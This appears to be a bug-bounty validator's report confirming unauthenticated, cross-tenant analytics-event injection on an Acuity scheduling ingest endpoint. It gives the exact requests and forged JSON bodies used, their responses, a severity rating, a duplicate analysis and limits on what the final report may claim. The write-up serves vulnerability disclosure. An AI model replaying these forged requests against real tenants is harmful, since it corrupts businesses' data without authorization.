# VALIDATOR — Candidate A: unauth analytics injection on `/api/scheduling/v1/ingest` (Acuity scheduling)

**Validator:** independent (did not find it). **Date:** 2026-12-14, 18:39–18:41 UTC.
**Budget used:** 4 HTTP requests total (1 GET control + 3 POST ingest — exactly the 3-ingest cap), all `curl -4`,
`X-Bug-Bounty: HackerOne-whocallme`, desktop-Chrome UA, ≥9 s pacing. Evidence in `/tmp/sqsp_s12/wave3/val/A/`.

## VERDICT: PASS — not a duplicate of the reported analytics family — severity Medium 5.3 (borderline Low), impact honestly = analytics data-integrity only

**CVSS 3.1:** `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:L/A:N` = **5.3 Medium** (identical vector the program already used for F196/F202/F204/F213/F218/F219).

---

## 1. My own reproduction (verbatim)

### R0 — control: the target ownerKey is public on the booking page (18:39:41)
```
GET /schedule/aa5388e2 HTTP/2  Host: careers.acuityscheduling.com
→ status=200 bytes=16854 ip=35.163.235.252
r0_page.html contains:  OWNER_KEY = 'aa5388e2'
```

### R1 — cross-tenant acceptance (18:39:56) — `status=204 bytes=0 time=0.616s`
```
POST /api/scheduling/v1/ingest HTTP/2
Host: careers.acuityscheduling.com
Content-Type: application/json
X-Secondo-Owner: aa5388e2        <-- header says T1 (careers)
Origin/Referer: careers.acuityscheduling.com
{r1.json}                        <-- body owner = d25a5c1a (T2, admin host, different business)
{"template":"","event_name":"BB_VAL_FORGED_EVENT_XYZ","owner":"d25a5c1a","product_area":"scheduling_csp_pylon",
 "action":"click","object_type":"page","val_note":"whocallme validator cross-tenant forgery 2026-12-14",
 "value":4242,"is_preview":false}
→ HTTP/2 204   (no body)
```
Header owner ≠ body owner, arbitrary `event_name`, arbitrary extra properties (`val_note`, `value`) — accepted.

### R2 — control: owner existence IS validated (18:40:12) — `status=401 bytes=67 time=0.577s`
```
same endpoint, identical body except owner:"deadbeef01"
→ HTTP/2 401
{"status_code":401,"message":"Unauthorized","error":"unauthorized"}
```

### R3 — no header / no origin at all, arbitrary verb + object_type (18:40:27) — `status=204 bytes=0 time=0.602s`
```
POST /api/scheduling/v1/ingest  (NO X-Secondo-Owner, NO Origin/Referer, no cookies)
{"template":"","event_name":"BB_VAL_FORGED_NO_HDR","owner":"aa5388e2","product_area":"scheduling_csp_pylon",
 "action":"purchase","object_type":"nonesuch_object_type","val_note":"no secondo header, arbitrary verb+object_type",
 "is_preview":false}
→ HTTP/2 204
```
Pure anonymous forgery, no client-generated header required, arbitrary `action`/`object_type` accepted.

**Reproduced from zero:** yes — fresh curl, fresh JSON, no reuse of the finder's requests. All three claims (cross-owner
conflict accepted, unauth acceptance without header, owner-existence control 401) reproduce exactly as the finder
recorded. The finder's 900 KB and 400-`invalid_tracking_parameters` rows I did NOT re-run (ingest budget exhausted);
their evidence (`reqs.log` 18:30–18:31, `bodies/ing1-3` = 400 bodies, `hng4` 900 287-byte body 204 in 1.57 s) is
internally consistent and I have no reason to doubt it, but the report writer should keep those two rows attributed to
the finder's own capture or re-run them.

## 2. The 7 answers

1. **Behaviour real and reproduced by me?** Yes — 3/3 claims reproduced verbatim (204 / 204 / 401 control).
2. **Host in scope, attacker realistic?** `careers.acuityscheduling.com` = `*.acuityscheduling.com`, IN scope. Attacker =
   fully unauthenticated internet user (R3 has no header/origin at all). OwnerKeys are public on every scheduling page
   (R0 shows `OWNER_KEY = 'aa5388e2'` in plain HTML), so "any tenant" is realistic.
3. **Boundary broken, enforced elsewhere?** Tenant attribution: the sink validates that the ownerKey *exists* (401 on a
   fake key — my R2) but not that the caller has any relationship to it (R1: header says T1, body says T2, 204). Event
   vocabulary: arbitrary `event_name`/`action`/`object_type`/extra fields accepted. Both are real gaps; neither is
   enforced on this route.
4. **Impact demonstrated, not conditional?** Partially — and this is the honest limit. Only *acceptance* (204) is
   proven. I looked for any public read surface that reflects per-owner analytics: none exists (`/api/scheduling/v1/*`
   exposes only `paypal/{config,orders,checkout-url}` + `ingest`; `/api/app/public/v1/*` is upload-only — wave-1/2 D6;
   the only `observability/*` paths recovered are Mastra/LLM-internal, not per-owner). Per-owner analytics are visible
   only to the authenticated business owner in the Acuity admin, which we cannot reach (login edge-403 per brief).
   **So impact = integrity of the tenant's analytics / pipeline data quality + arbitrary-900 KB volume abuse — no
   observable downstream effect was demonstrated.** That is exactly what the finder said; nothing to strip, nothing to
   add.
5. **Duplicate analysis:** see §3 — **NOT a duplicate** by sink + fix.
6. **Would an engineer fix it, ≥Low?** Yes-to-maybe. This is a server-side route (`X-Bug-Bounty`-style provenance
   ignored, owner existence checked in app code), so an engineer *can* bind the event to a session/origin and bound the
   schema; the four prior sinks in this family were all triaged as real Medium 5.3s on this program, which is the
   strongest evidence a triager here rates the class ≥Low.
7. **Severity honest?** Medium 5.3 is defensible purely by program precedent and the "I:L" is data-integrity-only.
   Without precedent this is a Low: no confidentiality, no availability, no demonstrated downstream effect, and the
   "victim" (a business's view/click counts being inflated) is the same harm the program already paid for five times.

## 3. Duplicate analysis (root cause + fix, sink by sink)

| Reported | Sink / host | Root cause & fix surface | vs Candidate A |
|---|---|---|---|
| F196 (+F218 re-report, operator-killed as dup of F196) | `api.bio.site /api/v2/analytics/events` (KrakenD, bio.site Go svc) | bio.site analytics service | Different host, different service, different codebase |
| F202 (+F213 re-report on same host with websiteId framing) | `clanker-events.squarespace.com /api/v1/clanker/events` (Java/Avro events-pipeline) | dataplatform ingest svc | Different host/service |
| F203 (+F219, F223 killed as dup F219) | `www.squarespace.com /api/census/*` | www marketing webapp | Different host/service |
| F204 | `events.squarespace.com /api/v1/events` | dataplatform V1 router | Different host/service |
| F102 / bio.site analytics forgery | same as F196 | same | same |

Precedent inside this program: **same class, different host/service was repeatedly submitted as separate findings**
(F196, F202, F203, F204, F219, F213 all filed), while **same-sink re-submits were killed by the operator as
duplicates** (F218 dup F196, F221 dup F203, F223 dup F219). Candidate A is a different host (`*.acuityscheduling.com`),
a different service (`scheduling-pylon`/"secondo" Acuity API), a different schema bucket (`event_name`/`product_area`
`scheduling_csp_pylon`), and a different validation layer: it is the only sink in the family that validates owner-key
existence (401) and rejects malformed bodies (400 `invalid_tracking_parameters`) — census (F219) and bio.site (F218)
accepted fake identifiers. Fixing any of the four reported sinks would not touch this route.

**Residual dup risk to disclose:** a triager who already has 5 open "unauth analytics injection" reports may mass-dup a
6th regardless of service. Mitigate in the report by leading with the owner-existence-vs-ownership distinction (this
sink *has* a validation layer that fails only on ownership) and by naming the specific fix (bind event owner to the
originating page session / sign the ingest call / bound the schema), which no other report claims.

## 4. What is missing for a stronger report

- **A downstream read-back.** The single request that would lift this from "accepted" to "stored + visible": a read of
  the business's own analytics/reporting surface. Both known paths are blocked here, not dead: (a) an authenticated
  Acuity business-owner session (secure.acuityscheduling.com) reading its own dashboard after ingesting a
  unique-marker event (`BB_VAL_FORGED_*` + a timestamped `value`), or (b) any internal metrics consumer that can be
  queried. If the operator can supply ONE Acuity owner login (or one test business), R1+readback in the same session
  would prove storage and justify Medium comfortably. Without it, this is acceptance-only — same evidence standard as
  F196/F202/F204/F218/F219, which is the only reason Medium holds.
- Volume/attribution second tenant: only 2 ownerKeys are available (aa5388e2/d25a5c1a); a third, unrelated tenant key
  harvested from a random public booking page would strengthen "any tenant" beyond the two wave-1 keys.
- The 900 KB and the 400-schema rows should be re-run by whoever writes the report (finder evidence only; my ingest
  budget was capped at 3).

## 5. What the report writer must NOT claim

- Do NOT claim the event is *stored* or *visible anywhere* — only 204 acceptance was observed.
- Do NOT claim "business analytics dashboards are polluted" as an observed fact — say "the sink accepts events
  attributed to any real business; downstream visibility could not be observed from an unauthenticated position".
- Do NOT claim this is the same bug/fix as F196/F202/F203/F204/F213 — different host, service, schema bucket, and a
  validation layer the others lack (owner-existence 401, schema 400). Name each sink separately.
- Do NOT claim a DoS/availability impact from the 900 KB body — one 900 KB event is a data-quality/cost issue, not A:N
  evidence; no rate-limit test was run and rate-limit probing is prohibited by the brief.
- Do NOT claim cross-tenant *data access* — nothing is read; the only "cross-tenant" element is attribution of a write.
- Do NOT claim captcha/session bypass — this endpoint never had one.
- Do NOT claim the header/body conflict is a privilege escalation — both keys are public on booking pages; the gap is
  that ownership (not existence) is unchecked.
